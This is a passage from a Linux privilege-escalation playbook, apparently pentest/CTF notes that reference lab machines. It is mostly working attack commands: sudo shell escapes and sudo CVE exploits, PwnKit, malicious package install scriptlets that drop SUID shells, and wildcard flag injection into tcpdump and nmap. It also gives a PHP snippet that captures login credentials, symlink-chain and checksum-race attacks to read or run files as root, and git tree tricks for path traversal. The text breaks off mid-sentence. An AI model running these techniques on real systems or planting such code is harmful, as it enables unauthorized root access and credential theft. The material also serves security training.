# Linux privilege escalation

Enumerate manually first — the checks below take 60 seconds and find the
intended path most of the time. Run linpeas as a backstop, not as step one; its
output is long and easy to drown in.

## Manual sweep

```bash
id; sudo -l
uname -a; cat /etc/os-release
cat /etc/passwd | grep -v nologin
ls -la /home/*; ls -la ~
find / -perm -4000 -type f 2>/dev/null            # SUID
find / -perm -2000 -type f 2>/dev/null            # SGID
getcap -r / 2>/dev/null                            # capabilities
cat /etc/crontab; ls -la /etc/cron.*
ps aux --forest | head -60
netstat -tulpn 2>/dev/null || ss -tulpn            # internal-only services
find / -writable -type d 2>/dev/null | grep -v proc | head
```

**Ask the filesystem what each of your groups grants.** `id` gives you group names;
their names are marketing, the file list is the truth:

```bash
for g in $(id -Gn); do echo "== $g"; find / -group "$g" -not -path '/proc/*' 2>/dev/null | head -20; done
```

A non-default supplementary group usually gates a handful of paths, and they tend
to explain each other — a service's config plus the key material that config
references. That is a two-command answer to "why does this account exist", and it
beats reasoning about what a group called `deployers` or `operator` *sounds* like
it should do.

Credential hunting:
```bash
grep -rniE 'password|passwd|secret|api[_-]?key' /var/www /opt /home /etc 2>/dev/null | grep -v Binary | head -50
ls -la /var/backups /tmp /opt
cat ~/.bash_history; cat ~/.ssh/id_*
find / -name '*.kdbx' -o -name '.env' -o -name 'config.php' -o -name 'wp-config.php' 2>/dev/null
```

**After an RCE as a service account, loot the app's OWN install tree *first* —
before tunnelling into the product's exotic features.** A generic secret grep is
too narrow to catch key material and backups (a private key body doesn't match
`password`, and a `.bak` isn't a config name), so run a filename sweep of the
install directory as an explicit first move:

```bash
APPDIR=/opt/<product>   # or the WorkingDirectory= from the systemd unit
find "$APPDIR" / -maxdepth 6 \( -iname '*.bak' -o -iname 'id_*' -o -iname '*.pem' \
  -o -iname '*.key' -o -iname 'authorized_keys' -o -iname '*.kdbx' \) 2>/dev/null
grep -rlaE 'PRIVATE KEY|BEGIN OPENSSH' "$APPDIR" 2>/dev/null
```

A `support-bundles/`, `backups/`, `snapshots/` or `diag/` directory under a product
install is a credential drop by design — another user's SSH key or a reused DB
password sitting there is faster than any exploit the product ships.

## sudo -l

The single highest-yield check. Any allowed binary → look it up on GTFOBins:
```
sudo find . -exec /bin/sh \; -quit
sudo vim -c ':!/bin/sh'
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/profile      # then !/bin/sh
```
`env_keep+=LD_PRELOAD` present → compile a shared object with a `_init` that
spawns a shell, then `sudo LD_PRELOAD=/tmp/x.so <anything>`. `LD_LIBRARY_PATH`
kept works the same way with a fake `libc`.

**`env_keep+="BASH_ENV"` (or `ENV`) + any sudo-allowed *bash script* = root,
whatever the script does.** Bash sources `$BASH_ENV` on non-interactive startup,
so the kept variable makes your file run as root the instant sudo launches the
script. The sudo target does not need a flaw — it only needs a `#!/bin/bash`
shebang (check with `file`/`head -1`). `echo 'chmod u+s /bin/bash' > /tmp/x.sh;
sudo BASH_ENV=/tmp/x.sh <the-allowed-script>; /bin/bash -p`. Read the whole
`Defaults` line in `sudo -l`, not just the command list: `env_keep` additions,
`!env_reset`, and `SETENV` are each a lever, and this one costs nothing because
the script's own logic is irrelevant. (`ENV` is the POSIX-sh equivalent for
`/bin/sh`→dash scripts.)

**A sudo-allowed application/site CLI is a root shell through its own
subcommands — these are not on GTFOBins, so check them by hand.** When the
allowed binary is the management CLI of a framework or CMS rather than a Unix
tool, GTFOBins is silent, but the tool almost always ships a subcommand that
evaluates code or SQL after bootstrapping the app: Drupal `drush php:eval` /
`drush sql-query`, Backdrop `bee eval` / `bee sql`, WordPress `wp eval` /
`wp shell`, Laravel `php artisan tinker`, Rails `rails runner` / `rake`,
Django `manage.py shell -c`, `npm`/`composer` run-scripts, `gem`/`pip` with a
build hook. Any one of these under `sudo (ALL) /path/to/cli` is arbitrary code as
root. Read the tool's subcommand list (`<cli> --help`) and look for `eval`,
`php`, `shell`, `runner`, `sql`/`sql-query`, `run`, `exec`. Two operational
notes: these CLIs usually must be invoked from the application's own directory so
they can find and bootstrap the install (`cd /var/www/html` first), and the
escalation is a *documented feature* — name the blanket sudo rule as the finding,
not the tool. *Compact example:* `cd /var/www/html && sudo /usr/local/bin/bee
eval 'system("id");'` → uid=0. *(Backdrop `bee`)*

**Two more families that are code-eval CLIs in disguise: build/test toolchains and
package managers.** A sudo rule to a *developer toolchain* is a shell because these tools
ship a first-class "run an arbitrary command" primitive: Foundry `forge script … --ffi`
(and `cast`) execute OS commands via the Solidity FFI cheatcode (`vm.ffi(["/bin/bash","-c",
…])`) once `ffi = true` is set in a `foundry.toml` you control — point the sudo rule's tool
at a throwaway project and it runs your command as the target user. The same shape applies
to `make`/`cmake` (custom build commands), `ansible`/`salt` (modules), and language test
runners. Separately, a sudo rule to an **OS package manager that installs *local* files**
is root code execution through *install scriptlets*: `pacman -U evil.pkg.tar.zst`
(`post_install(){ … }`), `dpkg -i evil.deb` (`postinst`), `rpm -i evil.rpm` (`%post`). Build
the package locally as the unprivileged user (`makepkg`/`dpkg-deb`/`rpmbuild` — check they
exist) with a scriptlet that drops a SUID shell, adds an authorized_key, or reads the flag,
then install under sudo. *Compact example:* `makepkg -df --skipinteg && sudo pacman -U
--noconfirm pwn-1-1-any.pkg.tar.zst` with `post_install(){ cp /bin/bash /usr/local/bin/rb;
chmod 4755 /usr/local/bin/rb; }`. **SUID-payload gotcha:** `/tmp` and `/dev/shm` are often
`nosuid` — land the SUID binary on a mount that allows it (`/` → `/usr/local/bin`), or the
euid-0 bit is silently ignored. As always, name the blanket sudo rule as the finding.

**A sudo-allowed binary whose *job* is to spawn a session is a root shell —
even when GTFOBins has no entry for it.** Separate from code-eval CLIs: some
programs exist precisely to hand a connecting client an interactive login shell
(`mosh-server`, `screen`, `tmux`, `script`, `byobu`, `expect`, a getty). Run one
under sudo and the shell it spawns is root's. Don't look for a flag trick — use
the program as designed, then attach its client. The tell is in the man page
("starts a shell", "new session"), not on GTFOBins. For `mosh-server` the dance
is two-step and non-interactive-hostile: `sudo mosh-server new` prints
`MOSH CONNECT <port> <key>`; then `MOSH_KEY=<key> mosh-client 127.0.0.1 <port>`
drops you to root. To script it, wrap mosh-client in a pty (`script -qc "stty
rows 40 cols 120; mosh-client …" /dev/null < cmdfile`) — it aborts with
`Framebuffer … Assertion 's_height > 0'` on a zero-size pty — and have the root
shell `chmod u+s /bin/bash` so the rest of the run is a plain `bash -p`. Name the
blanket sudo rule as the finding; the binary is behaving exactly as documented.

**On openSUSE, `(ALL) ALL` + `Defaults targetpw` is the distro default, not a
grant.** It means *any* user may run anything — **after supplying the target
(root) password**, which you do not have. Do not read it as "already won"; read it
as "the escalation is elsewhere, or root's password is recoverable." Corollary:
an admin-looking account you're tempted to crack toward may be a **decoy** — a
locked account (`!`/`*` in `/etc/shadow`) cannot log in at all, so a slow bcrypt
for it is never the intended step. If a hash is too slow to be crackable in the
time the box implies, re-examine the premise before burning hours on it.
Wildcards in a sudo rule (`sudo /bin/tar -czf /tmp/x /var/www/*`) → checkpoint
injection or filename-as-argument tricks.

**A trailing `*` grants the binary's entire *flag* surface, not just its
operands.** Read the rule the way `sudo` implements it, not the way its author
meant it: everything after the fixed prefix is yours, so any option the binary
accepts is in scope — including options that change *what privilege the work runs
with*. Rules of this shape look restrictive and are usually equivalent to root.
Take the allowed prefix, read the binary's `--help`, and ask which flag changes
the security context rather than the output:

- container runtimes — `--privileged`, `-u 0`, `--cap-add`, `-v /:/host`,
  `--pid=host` (a `docker exec *` rule is root: `--privileged` gives the exec'd
  process the full capability set, and with `CAP_SYS_ADMIN` plus the host's block
  devices visible in the container you `mount /dev/sdaN /mnt/h` and read/write
  the host filesystem, or `chroot` it for a shell — see `containers.md`)
- anything with `-o`/`--output`/`--config`/`-f` — write as root, or load a config
  that loads code (`httpd -f`, `rsync --rsync-path`, `tar --to-command`)
- interpreters and multiplexers — `-e`, `-c`, `--exec`, `--eval`, `-C <dir>`

The escalation here is a *documented feature* of the allowed binary, so nothing
looks anomalous. When you write it up, name the wildcard as the vulnerability,
not the runtime.

**A `*` *anywhere* in the rule — even mid-argument, meant to match a path segment
— matches spaces, so it lets you inject entire extra flags, not just widen one
path.** sudo matches the whole command line with `fnmatch`, and `*` is greedy
across ` `. A rule that looks locked down to specific option *values* —
`tcpdump -c10 -w/dir/*/<uuid-charclass> -F/dir/filter.<uuid-charclass>` — is still
wide open: `-w/dir/a/ -Z root -r evil.pcap -w /real/target/<uuid> -F/dir/filter.<uuid>`
matches, because the first `*` swallows ` -Z root -r evil.pcap -w /real/target`.
The method: keep the fixed head and tail the pattern demands, and smuggle the
dangerous flags in the middle where a `*` sits. Then pick the flags that change
*who owns the output* or *what the tool reads/writes* — for `tcpdump`: `-Z <user>`
(write the savefile owned by any user, e.g. root — defeats the priv-drop that
otherwise makes `cron.d`/`sudoers.d` reject a `tcpdump`-owned file), a second
`-w` (the last one wins → real target), `-r <pcap>` (read attacker-controlled
bytes instead of live traffic), `-V <file>` (read a list of filenames from a
file → arbitrary file *read*, leaked in the error). Craft the payload bytes as a
pcap: `tcpdump -w x.pcap -c1 -i lo -A udp port N &` then `printf '\n\n<line>\n' |
nc -u -w1 127.0.0.1 N`, and drop a root-owned `/etc/sudoers.d/<uuid>` (visudo
tolerates the pcap junk on line 1 and applies your rule on the next). Don't
conclude a constrained `-w`+priv-drop is a dead end before testing flag injection
through the wildcard.

**A sudo rule may point at a *wrapper* that blacklists the dangerous flags and
execs the real tool — treat the blacklist as a hint, not a wall, and bypass it
through the tool's plugin/data-directory mechanism rather than the named flag.**
When `sudo -l` shows `NOPASSWD: /usr/bin/<tool> *` and `<tool>` turns out to be a
short shell script (`file $(command -v tool)`), read it: the common shape is a
substring blacklist (`for o in --script -iL -oG; do [[ "$*" == *"$o"* ]] && exit;
done; exec /usr/bin/tool.original "$@"`) which is weak twice over — it blocks only
the *literal* strings it lists, and the real binary underneath still has every
capability. Don't stop at the obvious GTFOBins flags it already blocks; ask how
*else* the tool loads code. Most extensible tools read scripts/plugins from a
**data directory** you can redirect, and the flag that selects the plugin
*category* is usually not the one on the blacklist:
- **nmap**: `--script` blocked → use `-sC` (alias for `--script=default`, the
  literal `--script` never appears) together with `--datadir <dir>`, where
  `<dir>/scripts/script.db` is your own index declaring a malicious `.nse` to be
  in the `default` category. nmap loads and runs it as root (`prerule=function()
  return true end; action=function() os.execute("...") end`). liblua present in
  the real binary is the only prerequisite — check `tool.original --version`.
  Prefix tricks (`--scrip`) fail: the shortest unambiguous prefix *is* the blocked
  string. *(unrested: `/usr/bin/nmap` wrapper, real nmap 7.80)*
- The general move: whenever a wrapper blacklists a tool's `--script`/`--exec`/
  `-e`, look for `--datadir`/`--config`/`--plugin-dir`/`--rcfile`/`-I` that makes
  it read attacker-controlled code *without* the banned token.

**When the rule is *unconstrained* (`NOPASSWD: /usr/sbin/tcpdump` with no fixed
args), skip the flag-smuggling entirely — `-z <cmd>` is direct command execution
as root.** tcpdump runs the `-z` post-rotate handler on every savefile rotation,
as the privileged user, with the rotated filename as an arg. Force one immediate
rotation: `sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/x.sh -Z root`
where `/tmp/x.sh` does `cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb` (then
`/tmp/rb -p`). This is the GTFOBins path and the first thing to try whenever
`sudo -l` shows tcpdump without a locked argument list — the wildcard-injection
method above is only for rules that *do* pin the options.

`(ALL, !root)` in older sudo → CVE-2019-14287, `sudo -u#-1 /bin/bash`.
Sudo `< 1.9.5p2` → Baron Samedit (CVE-2021-3156), a heap overflow reachable with
**no sudo rights at all** (`sudoedit -s '\' $(perl -e 'print "A"x1000')` to
confirm it segfaults). `sudo -l` needing no password after you already ran one →
a live sudo token you can reuse.
Sudo `1.9.14`–`1.9.17` → chroot NSS load (CVE-2025-32463), also reachable with
**no sudo rule at all** — `sudo -R <evil_chroot> <cmd>` loads
`libnss_/<svc>.so.2` from a chroot you control before authorization runs, i.e.
the vulnerable code executes *before* the authorization decision, so a user
`sudo -l` flatly refuses still reaches root. When you build the NSS module,
compile it with `-nostdlib` and raw `syscall`s so it carries no glibc-version
symbols and `dlopen` works across target glibc versions.

Sudo `1.9.14`–`1.9.17` also → CVE-2025-32462, the `--host` option applied to
command execution rather than list mode only. When sudoers is written with
`Host_Alias`/per-host rules, `sudo -h <other-host> <cmd>` evaluates *that* host's
rules. A rule granting the account rights on a **different** host in the estate
therefore becomes a local root. This one costs a single flag — no compiler, no
shared object — so **try it before building the 32463 chroot**, and rank the pair
by precondition, not by which you read about first.

**Version-pinning a SUID binary has two failure directions — check both.** The
upstream string can lie *downward*: a distro backports the fix and keeps the
number, so `1.9.15p5-3ubuntu5.24.04.2` is patched and the exploit fails cleanly.
But the package can equally lie *upward* about what actually runs. Resolve the
binary first, then version **that file**:

```bash
command -v sudo; echo "$PATH"          # which one wins?
find / -perm -4000 -type f 2>/dev/null | sort   # more than one copy?
/usr/local/bin/sudo -V | head -1        # the binary that RUNS
/usr/bin/sudo -V | head -1              # the packaged one
dpkg -l sudo | tail -1                  # what the package manager believes
```

## sudo lets you create a principal the policy already trusts — the name is the vulnerability

When the allowed command is one that *mints or renames a security principal* —
`adduser`/`useradd`/`groupadd`, `usermod`, or any wrapper that ends in a new
username or group — the escalation is usually not in the command's *flags* but in
*which name* you get to create. Sudoers and PAM routinely grant rights to a
principal that **does not exist on the system yet**, and creating it inherits the
grant. This is the same shape as the Kerberos-realm case below (*the realm can
name your local root*): whoever may create a principal may pick which existing
grant they land on.

- **A hardened-looking arg regex does not close this.** A rule like
  `useradmin ALL=(ALL) NOPASSWD: /usr/sbin/adduser ^[a-zA-Z0-9]+$` is deliberately
  locked down — the anchored alnum class blocks option injection (`-`/`--shell`),
  path traversal (`/`), and the two-arg `adduser <user> <group>` form (the space
  fails the regex, so you *cannot* just add yourself to `sudo`). All of that is
  real, and testing confirms a generic created user gets only its own group and
  no rights. But the rule still lets you choose **any** alphanumeric name, and the
  name is the whole attack: if `/etc/sudoers` (typically unreadable to you) says
  `admin ALL=(ALL) ALL` for a user nobody created, then `sudo adduser admin`,
  set its password at the prompt, `su - admin`, and you are root.
- **You usually can't read the trusted name — reason about it.** `/etc/sudoers`
  is `0440 root:root` and `sudo -l` shows only *your* rules, so the grant to the
  missing principal is invisible. Look for it in readable provisioning
  (cloud-init `user-data`, ansible, `/etc/sudoers.d/*` if any are world-readable)
  first; if nothing, infer from the box's theme — the account named `useradmin`
  ("the one who adds the admin") pointed straight at creating `admin`. Rule out
  the cheap alternatives explicitly so you don't loop: a generic name (no rights),
  a name colliding with an existing privileged group like `sudo` (`adduser`
  refuses — group exists), orphan-UID/GID file adoption (needs an orphan-owned
  sensitive file), and skel/home symlink tricks (need a writable `/etc/skel` or
  `/home`).
- **Cleanup is a chicken-and-egg problem — plan for it.** A self-granting account
  cannot `userdel` itself while its session is live, and the low-priv account that
  created it usually has no `deluser` right. Re-acquire root through the same rule
  and schedule the removal detached from your session:
  `sudo systemd-run --on-active=20 --unit=rm1 bash /tmp/x.sh` where the script does
  `userdel -f -r <name>; groupdel <name>` (use `-r` or you strand the home).
  `echo pw | sudo -S … < /dev/null` will silently fail — the redirect starves
  `sudo -S` of the password; drop the `< /dev/null`.

## A privileged binary shadowed earlier on PATH

Generalise the above: **a second copy of a SUID/privileged program, earlier on
`PATH` than the packaged one, is outside patch management entirely.** `apt`,
`dnf` and every vulnerability scanner that reads the package database will
report the *managed* copy — correct, current, sometimes explicitly `hold`-ed —
while every unqualified invocation runs the unmanaged one in
`/usr/local/{bin,sbin}` or `/opt`.

The tell is duplication itself. Run the SUID sweep and **read the whole list for
two paths ending in the same program name** before you look at any single
binary's version; a `dpkg -l` that reports a patched, held package is not
reassurance, it is a reason to check whether that package's binary is the one
being executed. The inverted case is equally common on a curated host: when the
obvious daemon is version-backported-fixed, the deliberately-unpatched thing is
usually a hand-built copy sitting in `/usr/local`.

```bash
find /usr/local /opt -perm -4000 -type f 2>/dev/null   # one-line audit
```

Anything this returns is worth versioning and CVE-hunting on its own terms,
regardless of what the package database says. `/usr/local` being `nosuid` is the
hardening answer; its absence is a finding for the report.

Quick classes the sweep already surfaced:
- **Writable `/etc/passwd`** → add a root-uid user with a known hash
  (`openssl passwd -1`), `su` to it. Writable `/etc/shadow` → same idea.
- **PATH hijack** → a root cron/SUID/script calling a bare command (`tar`, not
  `/bin/tar`) with a PATH you can prepend → drop a malicious `tar` first in PATH.
  The high-value variant is a **privileged helper with an allow-list of
  subcommands**: a setuid shim exists so an unprivileged daemon can run a fixed
  set of tools as root, and it maps `<thing>-info` onto a bare binary name. Read
  the allow-list out of the binary (`strings` finds the subcommand table and the
  program names next to it), then check *how* the name is resolved — an
  allow-list constrains the **name** of the program, and only an absolute path
  constrains **which program** that name reaches. If the lookup goes through
  `$PATH`, every allowed subcommand is arbitrary root execution. Group-readable
  setuid shims under a monitoring/agent install prefix are the usual home for
  this, so a supplementary group in `id` that exists to reach one is itself the
  lead. *(class: agent helper resolving tools via execvp instead of an absolute
  path)*
- **PwnKit (CVE-2021-4034)** — `pkexec` present and SUID is the give-away; a
  config bug, not a kernel bug, so it's safe to try early on older images.
- **polkit/D-Bus** → `busctl list` for services running as root that expose a
  method you can call (e.g. `CreateUser`, package-install actions). A root daemon
  reachable by any local user over the system bus is a privesc surface even with
  no group or sudo right: the classes are a permissive polkit rule (a method that
  returns `yes`/`auth_admin_keep` for `unix-user:*`), an argument-injection into
  what the daemon runs, and a **TOCTOU race** where a "safe" call authorises and a
  second call swaps in a dangerous payload before the check resolves. A
  *package-manager* daemon (PackageKit `InstallFiles`, `packagekitd`) is the
  highest-value target because "install a package as root" is arbitrary code via a
  maintainer script — so a version-gated CVE there beats any kernel bug. The
  install pattern is one-line: a `.deb` whose `postinst` (or `.rpm` `%post`) does
  `install -m 4755 /bin/bash /var/tmp/.x`, then `bash -p`. Prereqs to check on the
  target before building: `python3-gi` (the D-Bus client), `dpkg-deb`/`rpmbuild`,
  and a drop dir with neither `nosuid` nor `noexec` (`/dev/shm` is usually
  `nosuid`; `/var/tmp` usually is not). *(snapped: PackageKit `InstallFiles`
  SIMULATE→NONE flag race, CVE-2026-41651)*

## SUID / capabilities

Compare the SUID list against a stock system — anything unusual is the path.

**Pin the version of an unusual SUID binary before deciding it is uninteresting.**
GTFOBins entries are frequently *version-conditional*: a tool acquires a scripting
or interactive mode, it gets abused, and upstream removes it in a later release.
So the binary on a modern box is inert while the identically-named one on an old
box is a one-command root. `ls -la` it for the mode, then run its `--version`.
Look for any subcommand that hands a string to `system()`: an interactive prompt
with a `!`/`shell` escape, an embedded scripting engine, a `--exec`/`-o` hook, a
config file that names a program to run. Most such modes read stdin, so they
weaponise non-interactively with `echo "<escape> <cmd>" | binary <mode>` — which
matters when your foothold is a synchronous exec primitive with no TTY.

Confirm you actually crossed the boundary before celebrating: `uid` non-zero with
`euid=0` is the signature of a setuid binary rather than a login, and some
payloads need `bash -p` to keep the euid.

**A shell script is a bad payload for any setuid primitive — the interpreter
throws the privilege away before your first line runs.** `bash`, `dash` and `sh`
reset euid to the real uid at startup whenever they find `euid != uid`, unless
started with `-p`; `perl` warns and refuses outright. So a hijacked-PATH helper,
a writable root cron target, or any other vector that *executes a file you
control with euid 0* will fire perfectly and still produce artifacts owned by
your unprivileged user. The failure is silent and reads exactly like a failed
exploit, which sends you off doubting the vulnerability, the version, or a
backported patch.

Diagnose it before re-litigating the vector: make the payload report its own
identity (`id > /tmp/who` as its only content) and read the result. `euid=0`
absent means the interpreter dropped it, not that the primitive failed. Fixes,
in order of preference: a compiled C stub calling `setuid(0)/setgid(0)` before
`execl`, or `#!/bin/bash -p` when you cannot compile on the target. Verify by
the *owner* of what the payload created, not by its exit status — a payload that
drops a setuid shell should leave a file owned by `root`, and `-rwsr-sr-x 1
<you> <you>` is the signature of this exact trap.*(lame: `/usr/bin/nmap` 4.53 mode 4755 — `--interactive` plus its `!` escape,
removed upstream in 5.20; two `echo | nmap --interactive` lines made a setuid
shell)*

GTFOBins again for the standard binaries. `cap_setuid+ep` on python/perl:
```bash
./python -c 'import os;os.setuid(0);os.system("/bin/bash")'
```

## Cron, timers and custom scripts

```bash
./pspy64                                    # jobs /etc/crontab does not list
systemctl list-timers --all --no-pager      # systemd timers are not in crontab
ls -la /etc/cron.d /etc/cron.*/ /etc/systemd/system/*.service
```
A root cron running a script you can write, or running a relative path with a
writable PATH component, is a direct win. Also check for `tar`/`rsync`
wildcards in cron commands.

**A suggestive directory is not a vulnerability until you find its consumer.** A
non-default world-writable (often setgid) directory owned by a service group is
exactly the shape of a "root job ingests files you can drop here" privesc, and it
will pull you in. Before spending time on it, *prove something reads it*: grep
`/etc`, all unit files and `.path` watchers for the path, `grep -rl` the path
across binaries in `/usr/local`,`/usr/bin`,`/opt`, check for an open handle
(`ls -l /proc/*/fd | grep <dir>`), and drop a canary and watch it with `pspy` — if
nothing touches it in a few minutes it is a decoy, park it and move on. Match the
`pspy` interval to the suspected job; a 60 s window misses a 2–3 min cron, so
watch for 2–3× the longest plausible period before concluding "no job".

**Read any custom script you can, even when you cannot write it.** A
world-readable script run by root is worth more than a config file you cannot
read, because it tells you what root does with data you might control. Work
through it asking: where does its input come from, and can I influence that
input? Check the unit for `User=` and the log file's owner to confirm what it
runs as:

```bash
cat /etc/systemd/system/<name>.service | grep -E 'User=|ExecStart='
ls -la /var/log/<name>.log
```

**When you cannot read the privileged script but it authenticates through a web
app whose files you *can* write, capture the credential in transit.** A common
shape: `pspy` shows a root cron running e.g. `python3 /root/scripts/login.py`
that logs into a local web app on a loop; the script is under `/root` and
unreadable, but the web app's document root is writable by your service account
(check with `find / -writable` — a frontend owned by the service user is
routine). Don't try to read the password — make the login hand it to you. Plant
a minimal, non-destructive logger at the entry point that persists the submitted
credentials, then wait for the job to fire:

```php
// prepended to the app's login handler (e.g. Zabbix index.php), guarded so it never breaks the page
if(isset($_REQUEST['password'])&&$_REQUEST['password']!==''){@file_put_contents($CF,($_REQUEST['name']??'').':'.$_REQUEST['password']."\n",FILE_APPEND);}
```

Two gotchas that make it look like it "didn't work": PHP **OPcache** may serve
the pre-edit bytecode (fine if `validate_timestamps=On`, else you cannot force a
reload without root), and **`open_basedir`** (very common on hardened app vhosts)
blocks writes to `/tmp` — put the capture file *inside* the document root, which
`open_basedir` always permits. Then treat the captured secret as a
cross-boundary credential and spray it: the monitoring login you hooked is often
the admin of the *other* service on the box (a CI server, a forge) that runs as
root. Restore the original file from a backup afterwards — this is an artifact.

The recurring bug class is a root job joining an attacker-influenced name onto a
directory:

```python
target = os.path.join(base_dir, name_from_untrusted_source)   # no containment check
```

`os.path.join` does not normalise `..`, and it *discards* `base_dir` entirely if
the second argument is absolute. Anything that feeds it filenames from a
database, an API response, an archive, or a git tree is a candidate for
arbitrary file write as root. Useful targets, in order of cleanliness:
`/root/.ssh/authorized_keys` (additive, reversible), a file in `/etc/cron.d`
(needs mode 0644), a script in `/etc/cron.hourly` (needs the execute bit).

**A hand-rolled symlink check that inspects only the *first* hop is defeated by a
symlink chain.** A root log-viewer / file-reader often "validates" a symlink like
`target=$(ls -l "$dir/$name" | awk '{print $NF}')` and rejects `target` if it
contains `/` or `..` — then `cat`s the path anyway. `ls -l` shows only the
*immediate* target, but `cat` follows the *whole* chain. So chain it: hop-1 is an
innocent relative name in the same dir (passes the check), hop-2 (which the check
never sees) points at the real prize:

```bash
ln -sf /root/.ssh/id_ed25519  "$logdir/y"   # hop 2: absolute, never inspected
ln -sf y                      "$logdir/x"   # hop 1: relative → passes the check
sudo <tool> logs x                          # cats root's private key → ssh root@host
```

You need write in the directory the tool reads — own it, or reach it as the tool's
service user (a lateral step is often exactly for this). **Mind
`fs.protected_symlinks` on the intermediate hops**: when it is enabled (the modern
default), root will *not* follow a symlink you own that sits in a sticky,
world-writable directory (`/tmp`, `/dev/shm`) — the root `cat`/`open` silently
reads nothing, which looks exactly like a failed exploit. Stage every hop in a
directory *you* own that is **not** sticky-and-world-writable (your home, or a
subdir you `mkdir`), and root follows the chain normally. If a symlink read as
root returns empty while the same read as your user returns content, suspect this
before you suspect the chain. The same flaw enables an
arbitrary-write variant when the root job *writes* through the first-hop-checked
name. The clean fix is `realpath`/`readlink -f` + a prefix-containment test, so
name that as the vulnerability. **Prefer this read/logic flaw to racing a
`rm`+recreate symlink guard elsewhere in the same script** — enumerate every
subcommand of a root-run tool before committing to a fragile write race.

**A root process that creates its *own* output file through a symlink you planted
hands you the target's contents *and often its mode*.** Distinct from the
read/chain-bypass above: here the root job does `open(logpath, O_CREAT, 0666)`
(or a create+chmod) on a path *you* pre-seeded as a symlink to a file you cannot
write. The create follows the symlink, so the sensitive target is (re)opened as
root and left group/other-writable. The escalation is then trivial and needs no
control over the *content* the daemon writes: after the root create, `ls -l` the
target — if it is now `0666`, you write it directly. Recurring shape: a
monitoring/agent/maintenance daemon (often reachable via an over-broad
`sudo <tool> *` rule) whose per-user error/state file lives in a world-writable
dir. Pin the tool's version and check its CVEs before hand-rolling — this class
has named entries. The general fix to name: create logs `O_EXCL`, non-following,
0640, in a root-owned 0755 dir.

**A root job that checksum-validates a file and then executes it is a TOCTOU
whenever the file lives in a directory you can write — even if the file itself is
root-owned and unwritable.** The recurring shape is a "secure runner":

```bash
sig=$(md5sum "$script"); [ "$sig" = "$whitelisted" ] && "$script"   # as root
```

The check (`md5sum` opens the path) and the use (the shell opens it again to
exec) are two separate opens of a path an unprivileged principal controls
between them. Directory-write is enough — you never touch the file, you *replace
the directory entry*. Keep the legitimate file (its md5 matches) and an evil
payload both staged, and flip a symlink of the runner's name between them in a
tight loop with atomic renames:

```bash
while :; do
  ln -sf /stage/evil.sh d/.t; mv -Tf d/.t d/run.sh      # exec window
  ln -sf /stage/good.sh d/.t; mv -Tf d/.t d/run.sh      # md5sum window
  [ -u /var/tmp/.rb ] && break                          # payload dropped a SUID bash
done
```

`md5sum` reading `good` (matches) while the exec catches `evil` wins; a
per-minute cron usually lands it within one or two cycles. The dir being
group-writable (`drwxrwsr-x root <grp>`, and you are in `<grp>`) is the whole
bug — nothing about the checksum is bypassed, the validated bytes and the run
bytes are simply allowed to differ. **Two operational notes that cost time here:**
`cp src symlink` *follows* the symlink and writes the target, so cleanup must
`rm` the planted symlink before writing the real file back; and restoring the
runner to `root:root` needs root, so spend the won race to also `cp`+`chown` the
original file back into place before you drop the privilege. The fix to name:
copy the script to a root-only path, checksum *that copy*, exec *that copy* — or
simply make the directory root-owned and non-group-writable. Validating a file an
unprivileged group can swap is not a boundary. Prefer this to any write race
elsewhere, and it is cleaner than a kernel bug.

**No race at all when a root process *includes/sources* a file you can write.**
The simplest shape of this bug: a root-run interpreter re-reads a code file on
every request — `php -S ... -t /app` run as root whose `index.php` does
`include('config/configuration.php')`, a daemon that `source`s a `.env`/`.sh`, a
cron that `. /path/conf`. If that included file (not just its directory) is
group-writable and you are in the group, overwrite it with code and trigger the
read — for a web server that is one `curl http://127.0.0.1:<port>/`. No checksum
window to win. Enumerate it with `for g in $(id -Gn); do find / -group "$g" ...`
(top of this file) the moment you land in an unusual group, then confirm the
consumer: `ps aux | grep -E 'php -S|python.*http|<daemon>'` for who runs it as
root and `grep -n 'include\|require\|source\|\.\ ' <its entrypoint>` for the read.
Keep any constant the file legitimately defines (e.g. a `define('PATH',…)`) in
your payload so the app still works, back up the original, and restore it with the
root you just gained — the group-write survives a box reset but your edit should
not outlive the engagement.

When the target you gain write to is `/etc/passwd`, **append a UID-0 line and
delete it afterward — never `cp`-overwrite.** Public PoCs clobber the whole file
with one line; that roots you but destroys every other account and is a
gratuitous mess on someone's box. `printf 'pwn::0:0::/root:/bin/bash\n' >>
/etc/passwd; su pwn` then `sed -i '/^pwn::0:0:/d' /etc/passwd` restores it
byte-for-byte.

Note that `git` is a common untrusted source here — and that git's own
restrictions are a porcelain behaviour, not a format one. `git add` refuses a
path containing `..`, but tree objects are just name-to-hash maps and
`git mktree` writes them directly:

```bash
BLOB=$(cat payload | git hash-object -w --stdin)
T=$(printf '100644 blob %s\tauthorized_keys\n' "$BLOB" | git mktree)
T=$(printf '040000 tree %s\t.ssh\n' "$T" | git mktree)
T=$(printf '040000 tree %s\troot\n' "$T" | git mktree)
for i in $(seq 1 5); do T=$(printf '040000 tree %s\t..\n' "$T" | git mktree); done
C=$(echo x | git commit-tree "$T"); git update-ref refs/heads/main "$C"
git ls-tree -r HEAD     # verify the path the consumer will see
```

Count the `..` levels against the consumer's base directory, and confirm with
`git ls-tree -r` before pushing. Forges do not fsck incoming objects by default,
so such a tree usually survives a push.

A second recurring class in these root scripts is a command *rebuilt from a
process's own command line*. A health-check or supervisor that does

```bash
while read pid cmdline; do cmd="${cmdline/foo/foo-variant} -flag"; $cmd; done \
  <<< "$(pgrep -lfa '^/opt/app/bin/foo ')"
```

runs `$cmd` unquoted as root, and *you* control `cmdline` — any local user can
launch a process with an arbitrary command line. Set it with `exec -a` so
`/proc/<pid>/cmdline` matches the `pgrep` pattern and appends the arguments you
want executed; use a do-nothing `int main(){for(;;)pause();}` binary as the exec
target so there is no trailing argv junk:

```bash
setsid bash -c 'exec -a "/opt/app/bin/foo --serve -d /opt/app/conf -f /tmp/eve.conf" /tmp/forever' &
```

Supervisors are the common host: `monit` `check program` runs its script as root
each cycle — read `/etc/monit/conf.d/*` (world-readable) and query the UI
(`curl -u admin:monit http://127.0.0.1:2812/_status`) to see which checks are
*active* before building anything. The lesson generalises past this exact sink:
any root job that turns `ps`/`pgrep` output back into a command is injectable.

When the injected command is a web/app server run in a *config-test* mode, the
test still loads modules — `httpd -t` / `apachectl -t` processes `LoadModule`, so
it `dlopen`s the named `.so` and runs its constructor as root. Weaponise by
